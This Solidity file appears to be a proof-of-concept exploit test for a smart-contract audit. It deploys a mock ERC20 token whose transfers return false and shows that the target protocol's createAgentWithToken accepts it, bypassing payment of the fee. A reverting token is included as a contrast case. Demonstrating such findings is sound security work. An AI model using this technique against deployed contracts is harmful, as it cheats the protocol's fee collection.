// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnERC20_9015_L09_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return false;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return false;
    }

    function totalSupply() external pure returns (uint256) {
        return 0;
    }
}

contract RevertingERC20_9015_L09_r1 {
    function transferFrom(address, address, uint256) external pure returns (bool) {
        revert("transfer failed");
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        revert("transfer failed");
    }

    function balanceOf(address) external pure returns (uint256) {
        return 0;
    }

    function allowance(address, address) external pure returns (uint256) {
        return 0;
    }

    function totalSupply() external pure returns (uint256) {
        return 0;
    }
}

contract Exploit_9015_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(blueprint.feeCollectionWalletAddress());
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_false_return_token", 1);

        FalseReturnERC20_9015_L09_r1 falseToken = new FalseReturnERC20_9015_L09_r1();
        _measureToken(address(falseToken));
        blueprint.addPaymentAddress(address(falseToken));
        blueprint.setCreateAgentTokenCost(address(falseToken), 100e18);

        vm.prank(attacker);
        bytes32 pid = keccak256("false-return-project");
        bool bypassed;
        try blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(falseToken)) {
            bypassed = true;
        } catch {
            bypassed = false;
        }
        assertTrue(bypassed, "bypass should succeed with false-returning token");

        RevertingERC20_9015_L09_r1 revToken = new RevertingERC20_9015_L09_r1();
        blueprint.addPaymentAddress(address(revToken));
        blueprint.setCreateAgentTokenCost(address(revToken), 100e18);
        vm.prank(attacker);
        bytes32 pid2 = keccak256("reverting-project");
        bool reverted;
        try blueprint.createAgentWithToken(pid2, "proposal", address(0), "server", address(revToken)) {
            reverted = false;
        } catch {
            reverted = true;
        }
        assertTrue(reverted, "reverting token should revert");
    }
}
